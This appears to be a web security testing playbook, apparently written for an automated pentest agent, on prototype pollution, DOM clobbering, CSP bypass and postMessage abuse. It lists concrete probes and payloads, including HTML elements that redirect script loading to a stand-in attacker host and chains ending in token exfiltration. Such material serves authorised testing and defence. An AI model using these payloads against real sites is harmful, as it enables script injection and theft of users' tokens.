# Prototype Pollution, DOM Clobbering & Sanitizer / CSP Bypass

## 1. Client-Side Prototype Pollution Discovery

Test in headless Playwright against SPA routes:
1. Query/Hash probes:
   - `?__proto__[artexpp]=1`
   - `?__proto__.artexpp=1`
   - `?constructor[prototype][artexpp]=1`
   - `#__proto__[artexpp]=1`
2. Runtime assertion in Playwright: evaluate `(() => ({}).artexpp)()` — if `"1"`, pollution is real (skip `hasOwnProperty` hallucinations).
3. Safe gadget hunt:
   - Inspect global script libraries (`lodash`, `jquery`, `vue`, `handlebars`, `analytics`, Google Tag Manager, Adobe DTM, `webpack` publicPath `__webpack_require__.p`).
   - Classic script-injection gadgets: `scriptSrc`, `src`, `transport_url`, `data`, `innerHTML`, `onload`, `document.currentScript` fallback props.
   - Combine polluted property with CSP-whitelisted CDNs (`www.gstatic.com`, `unpkg.com`, Angular/Vue template gadgets, JSONP endpoints allowed in `script-src`) when CSP omits `'unsafe-inline'`.

## 2. Server-Side Prototype Pollution (Non-Destructive Detection)

In `non_destructive` mode, **never** overwrite `status=500` globally on live traffic or pollute OS processes directly; use safe, reversible or request-local side-effect oracles:
1. **JSON Spaces Oracle (Express)**: Send `{"__proto__":{"json spaces":10}}` and check if JSON response formatting indents (remember to verify whether pollution persists globally and prefer per-request/cleanable endpoints).
2. **CORS / Header / Status Reflection**: Pollute `"exposedHeaders": ["X-Artex-Check"]` or `charset` override.
3. **EJS / Pug / Handlebars AST Gadgets** (strict PoV verification only): Check template compilation paths for `escapeFunction`, `block`, `line`, `outputFunctionName`, `allowProtoMethodsByDefault`.

## 3. DOM Clobbering Attack Choreography (CSP `'self'` / HTML Injection Escalation)

When you have HTML Injection (`">...`) AND `<script>` / `onload=` is blocked by WAF or strict CSP (`script-src 'self'` without `'unsafe-inline'`):
1. Search JS bundles (`js_audit`) for `window.<name>`, `document.<name>`, or `<global>.<prop> || fallback` patterns (e.g. `window.CONFIG.apiBase`, `document.currentScript.src`, `webpackConfig.publicPath`).
2. Inject named HTML elements whose `id` / `name` clobber DOM lookups:
   - Single variable: `<a id="CONFIG_URL" href="https://controlled.example/main.js">`
   - Nested attribute (`window.a.b`): `<form id="a"><input id="b" name="b" value="..."></form>` OR `<a id="a"></a><a id="a" name="b" href="//controlled.example/app.js">` (HTMLCollection indexing!).
3. Verify in Playwright that the site's legitimate whitelisted JS reads the clobbered DOM property and alters fetch/script origin or redirects sensitive tokens/requests.

## 4. `postMessage` & WebMessage Exploitation

1. Enumerate `window.addEventListener("message", ...)` listeners via static `js_audit` + Playwright runtime listener inspection.
2. Check for broken origin checks:
   - Missing `event.origin` validation altogether
   - Partial regex (`origin.indexOf("target.com") !== -1` bypassed by `https://target.com.attacker.tld`, unescaped dots `target.com` matching `targetXcom`)
   - `event.source === window.opener` assumptions bypassed via `window.open` / iframe swap.
3. Chain sink: `innerHTML`, `location.href = msg.url`, token exfiltration via `postMessage(token, "*")`.
